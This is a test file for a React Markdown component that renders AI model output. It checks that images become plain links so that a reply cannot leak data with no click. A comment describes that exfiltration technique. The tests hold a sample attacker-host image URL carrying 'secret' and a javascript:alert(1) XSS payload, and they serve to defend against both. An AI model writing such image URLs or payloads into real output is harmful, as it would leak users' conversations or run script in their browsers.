// @vitest-environment jsdom
import '@testing-library/jest-dom/vitest';
import { cleanup, render, screen } from '@testing-library/react';
import { afterEach, describe, expect, it } from 'vitest';

import { Markdown } from './Markdown';

afterEach(cleanup);

describe('Markdown', () => {
  it('renders markdown as HTML rather than literal text', () => {
    render(
      <Markdown
        text={'Get a **key** from the [dashboard](https://x.test).\n\n1. one\n2. two\n3. three'}
      />,
    );

    // **key** -> <strong>, not literal asterisks
    expect(screen.getByText('key').tagName).toBe('STRONG');
    expect(screen.queryByText(/\*\*key\*\*/)).toBeNull();

    // [dashboard](url) -> anchor opening in a new tab
    const link = screen.getByRole('link', { name: 'dashboard' });
    expect(link).toHaveAttribute('href', 'https://x.test');
    expect(link).toHaveAttribute('target', '_blank');
    expect(link).toHaveAttribute('rel', expect.stringContaining('noopener'));

    // ordered list -> three <li>
    expect(screen.getAllByRole('listitem')).toHaveLength(3);
  });

  it('renders inline code and fenced code blocks', () => {
    const { container } = render(
      <Markdown text={'run `npm test` first\n\n```bash\necho hi\n```'} />,
    );
    expect(container.querySelector('code')).not.toBeNull();
    expect(container.querySelector('pre')).not.toBeNull();
    expect(screen.getByText('npm test').tagName).toBe('CODE');
  });

  // The `prose` plugin is not installed, so the elements have to carry real
  // utilities: the CSS reset would otherwise flatten the list.
  it('carries its own utilities on lists, inline code and links', () => {
    const { container } = render(<Markdown text={'- one\n- two\n\n`x` and [a](https://x.test)'} />);

    expect(container.querySelector('ul')).toHaveClass('list-disc');
    expect(container.querySelector('code')).toHaveClass('text-crimson');
    expect(container.querySelector('a')).toHaveClass('text-crimson');
  });

  // Model output is rendered here, and an image would load with no click: its
  // URL can carry the conversation to whoever wrote it into the reply.
  it('renders an image as a link to it, never as an image', () => {
    const { container } = render(
      <Markdown text={'Done. ![a chart](https://attacker.test/c.png?d=secret)'} />,
    );

    expect(container.querySelector('img')).toBeNull();
    const link = screen.getByRole('link', { name: 'a chart' });
    expect(link).toHaveAttribute('href', 'https://attacker.test/c.png?d=secret');
    expect(link).toHaveAttribute('rel', expect.stringContaining('noreferrer'));
  });

  it('labels an image with no alt text by its address', () => {
    const { container } = render(<Markdown text={'![](https://attacker.test/p.gif)'} />);

    expect(container.querySelector('img')).toBeNull();
    expect(screen.getByRole('link', { name: 'https://attacker.test/p.gif' })).toBeInTheDocument();
  });

  it('keeps a linked image to its label, without a link inside the link', () => {
    const { container } = render(
      <Markdown text={'[![build passing](https://badge.test/b.svg)](https://x.test/ci)'} />,
    );

    expect(container.querySelector('img')).toBeNull();
    expect(container.querySelectorAll('a')).toHaveLength(1);
    expect(screen.getByRole('link', { name: 'build passing' })).toHaveAttribute(
      'href',
      'https://x.test/ci',
    );
  });

  it('still filters the address an image becomes a link to', () => {
    const { container } = render(<Markdown text={'![x](javascript:alert(1))'} />);

    expect(container.querySelector('img')).toBeNull();
    expect(container.querySelector('a')?.getAttribute('href') ?? '').not.toContain('javascript');
  });
});
